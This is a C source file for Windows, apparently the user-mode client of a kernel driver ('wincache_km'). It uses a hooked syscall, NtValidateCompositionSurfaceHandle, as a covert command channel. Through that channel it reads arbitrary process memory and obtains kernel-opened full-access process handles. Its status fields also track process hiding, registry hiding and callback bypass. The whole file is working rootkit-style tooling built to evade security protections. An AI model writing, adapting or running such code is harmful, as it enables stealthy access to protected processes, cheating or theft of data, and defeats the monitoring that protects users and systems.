
#include <windows.h>
#include <stdio.h>
#include <stddef.h>

typedef LONG NTSTATUS;
typedef NTSTATUS (NTAPI *pfnValidate)(HANDLE h, ULONG64 a2, ULONG64 a3, ULONG64 a4, ULONG64 a5, ULONG64 a6);
typedef HRESULT (WINAPI *pfnCreate)(DWORD, void*, HANDLE*);
#define MAGIC 0x4D4D4F434B435257ULL
#define PKEY L"SYSTEM\\CurrentControlSet\\Services\\wincache_km\\Parameters"

typedef struct _KM_STATUS {
    ULONG enabled, deny, linksOff, hiddenCount, policyLoaded, filterOn, regCallbackOn, objCbOn;
    ULONG cntEnumKey, cntEnumVal, cntQueryVal, lastErr, imgCount, pathCount, regKeyCount, regValCount, reloads;
    WCHAR img0[32]; WCHAR path0[80];
    ULONG obStatus, hiddenPid, hiddenPid2, tWanted, tFound, cntBypass, inReg, tN;
    ULONG tW[12], tF[12];
    ULONG obCalls, obMatched, obStage, obLastPid, cidFound, cidThHid, commHooked, commCalls;
    ULONG commDbg;
} KM_STATUS;

typedef struct _COMM_IO { ULONG cmd; ULONG result; UCHAR data[2048]; } COMM_IO;

/* channel commands 2 (read) and 3 (handle): same payloads as the IOCTLs */
typedef struct _KM_READ_REQ { ULONG pid; ULONG size; ULONG64 addr; } KM_READ_REQ;
typedef struct _KM_READ_IO { ULONG st; ULONG got; ULONG64 base; ULONG64 addr; UCHAR data[1024]; } KM_READ_IO;
typedef struct _KM_HANDLE_REQ { ULONG pid; ULONG access; } KM_HANDLE_REQ;
typedef struct _KM_HANDLE_IO { ULONG st; ULONG access; ULONG64 handle; } KM_HANDLE_IO;

static void do_read(pfnValidate val, HANDLE sh, COMM_IO* io, ULONG pid, ULONG64 addr, ULONG size)
{
    ZeroMemory(io, sizeof(*io));
    io->cmd = 2;
    KM_READ_REQ* rq = (KM_READ_REQ*)io->data;
    rq->pid = pid; rq->size = size; rq->addr = addr;
    NTSTATUS st = val(sh, 0, 0, 0, MAGIC, (ULONG64)(ULONG_PTR)io);
    KM_READ_IO* o = (KM_READ_IO*)io->data;
    printf("cmd2 st=0x%08lX READ pid=%lu base=0x%llX addr=0x%llX st2=0x%lX got=%lu\n",
           (ULONG)st, pid, (unsigned long long)o->base, (unsigned long long)o->addr, o->st, o->got);
    for (ULONG i = 0; i < o->got; i++) {
        printf("%02X ", o->data[i]);
        if ((i & 15) == 15) printf("\n");
    }
    if (o->got) printf("\n");
    char asc[65]; ULONG n = o->got < 64 ? o->got : 64;
    for (ULONG i = 0; i < n; i++) asc[i] = (o->data[i] >= 32 && o->data[i] < 127) ? (char)o->data[i] : '.';
    asc[n] = 0;
    printf("CHAN_ASC=\"%s\"\n", asc);
}

static void do_hget(pfnValidate val, HANDLE sh, COMM_IO* io, ULONG pid)
{
    ZeroMemory(io, sizeof(*io));
    io->cmd = 3;
    KM_HANDLE_REQ* rq = (KM_HANDLE_REQ*)io->data;
    rq->pid = pid; rq->access = 0;      /* 0 => PROCESS_ALL_ACCESS */
    NTSTATUS st = val(sh, 0, 0, 0, MAGIC, (ULONG64)(ULONG_PTR)io);
    KM_HANDLE_IO* o = (KM_HANDLE_IO*)io->data;
    printf("cmd3 st=0x%08lX HGET pid=%lu st=0x%lX access=0x%lX handle=0x%llX res=0x%lX\n",
           (ULONG)st, pid, o->st, o->access, (unsigned long long)o->handle, io->result);
    if (o->st != 0 || !o->handle) return;
    HANDLE h = (HANDLE)(ULONG_PTR)o->handle;
    char name[300]; DWORD n = sizeof(name); name[0] = 0;
    QueryFullProcessImageNameA(h, 0, name, &n);
    printf("CHAN_NAME pid=%lu name=%s\n", (DWORD)GetProcessId(h), name);
    /* base via cmd 2, then ReadProcessMemory on the kernel-opened handle */
    KM_READ_IO rio; ZeroMemory(io, sizeof(*io));
    io->cmd = 2;
    KM_READ_REQ* rr = (KM_READ_REQ*)io->data;
    rr->pid = pid; rr->size = 0; rr->addr = 0;
    val(sh, 0, 0, 0, MAGIC, (ULONG64)(ULONG_PTR)io);
    RtlCopyMemory(&rio, io->data, sizeof(rio));
    if (rio.base) {
        char mz[2] = {0}; SIZE_T rd = 0;
        BOOL rok = ReadProcessMemory(h, (LPCVOID)(ULONG_PTR)rio.base, mz, 2, &rd);
        DWORD rerr = rok ? 0 : GetLastError();
        printf("CHAN_RPM=%d err=%lu %s\n", rok ? 1 : 0, rerr,
               rok ? ((mz[0] == 'M' && mz[1] == 'Z') ? "MZ" : "??") : "-");
    }
    CloseHandle(h);
}

int wmain(int argc, wchar_t** argv)
{
    HMODULE dcomp = LoadLibraryW(L"dcomp.dll");
    pfnCreate cf = dcomp ? (pfnCreate)GetProcAddress(dcomp, "DCompositionCreateSurfaceHandle") : NULL;
    if (!cf) { printf("no dcomp\n"); return 1; }
    HANDLE sh = NULL;
    HRESULT hr = cf(GENERIC_ALL, NULL, &sh);
    printf("surface hr=0x%08lX h=%p\n", hr, sh);
    if (!sh) return 1;
    HMODULE w32 = LoadLibraryW(L"win32u.dll");
    pfnValidate val = (pfnValidate)GetProcAddress(w32, "NtValidateCompositionSurfaceHandle");
    printf("validate=%p\n", val);
    if (!val) return 1;
    NTSTATUS st = val(sh, 0, 0, 0, 0, 0);
    printf("baseline st=0x%08lX\n", (ULONG)st);
    if (argc < 2 || wcscmp(argv[1], L"serve") != 0) return 0;

    HKEY k;
    if (RegCreateKeyExW(HKEY_LOCAL_MACHINE, PKEY, 0, NULL, 0, KEY_SET_VALUE, NULL, &k, NULL)) { printf("reg fail\n"); return 1; }
    DWORD pid = GetCurrentProcessId(), hv = (DWORD)(ULONG_PTR)sh;
    RegSetValueExW(k, L"CommPid", 0, REG_DWORD, (BYTE*)&pid, 4);
    RegSetValueExW(k, L"CommHandle", 0, REG_DWORD, (BYTE*)&hv, 4);
    RegCloseKey(k);
    printf("published pid=%lu handle=0x%lx\n", pid, hv);
    Sleep(1500);

    static COMM_IO io;
    ZeroMemory(&io, sizeof io);
    io.cmd = 0;
    st = val(sh, 0, 0, 0, MAGIC, (ULONG64)(ULONG_PTR)&io);
    printf("cmd0 st=0x%08lX result=%lu\n", (ULONG)st, io.result);
    KM_STATUS* s = (KM_STATUS*)io.data;
    printf("status en=%lu deny=%lu hidden=%lu pol=%lu regcb=%lu objcb=%lu cid=%lu commHooked=%lu commCalls=%lu dbg=0x%lX\n",
           s->enabled, s->deny, s->hiddenCount, s->policyLoaded, s->regCallbackOn, s->objCbOn, s->cidFound,
           s->commHooked, s->commCalls, s->commDbg);
    io.cmd = 1; ZeroMemory(io.data, sizeof io.data);
    st = val(sh, 0, 0, 0, MAGIC, (ULONG64)(ULONG_PTR)&io);
    printf("cmd1 st=0x%08lX result=%lu\n", (ULONG)st, io.result);
    io.cmd = 0; ZeroMemory(io.data, sizeof io.data);
    st = val(sh, 0, 0, 0, MAGIC, (ULONG64)(ULONG_PTR)&io);
    printf("cmd0b st=0x%08lX commCalls=%lu\n", (ULONG)st, s->commCalls);

    if (argc >= 4 && wcscmp(argv[2], L"-read") == 0) {
        ULONG tpid = (ULONG)_wtoi(argv[3]);
        ULONG64 taddr = (argc >= 5) ? _wtoi64(argv[4]) : 0;
        ULONG tsize = (argc >= 6) ? (ULONG)_wtoi(argv[5]) : 16;
        do_read(val, sh, &io, tpid, taddr, tsize);
    } else if (argc >= 4 && wcscmp(argv[2], L"-hget") == 0) {
        do_hget(val, sh, &io, (ULONG)_wtoi(argv[3]));
    }
    /* keep the surface alive one more tick so a pending command cannot dangle */
    Sleep(300);
    RegDeleteKeyValueW(HKEY_LOCAL_MACHINE, PKEY, L"CommPid");
    RegDeleteKeyValueW(HKEY_LOCAL_MACHINE, PKEY, L"CommHandle");
    printf("unpublished\n");
    return 0;
}
